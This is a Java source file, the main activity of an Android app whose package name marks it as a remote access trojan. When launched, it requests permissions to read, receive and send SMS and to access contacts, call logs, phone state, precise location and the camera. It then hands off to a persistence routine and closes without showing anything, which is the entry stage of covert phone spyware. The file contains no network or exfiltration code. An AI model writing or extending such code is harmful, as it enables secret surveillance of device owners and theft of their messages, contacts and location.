package com.reconstruction.rat.ui;

import android.Manifest;
import android.app.Activity;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;

import com.reconstruction.rat.persistence.Persistence;
import com.reconstruction.rat.util.Logx;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    private static final int REQUEST_PERMISSIONS = 0x1001;

    private static final String[] REQUIRED = {
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        List<String> missing = new ArrayList<>();
        for (String permission : REQUIRED) {
            if (checkSelfPermission(permission) != PackageManager.PERMISSION_GRANTED) {
                missing.add(permission);
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU
                && checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
            missing.add(Manifest.permission.POST_NOTIFICATIONS);
        }

        if (!missing.isEmpty()) {
            requestPermissions(missing.toArray(new String[0]), REQUEST_PERMISSIONS);
        } else {
            bootstrap();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQUEST_PERMISSIONS) {
            bootstrap();
        }
    }

    private void bootstrap() {
        try {
            Persistence.bootstrap(this);
        } catch (Exception e) {
            Logx.e("bootstrap: " + e.getMessage());
        }
        finish();
    }
}
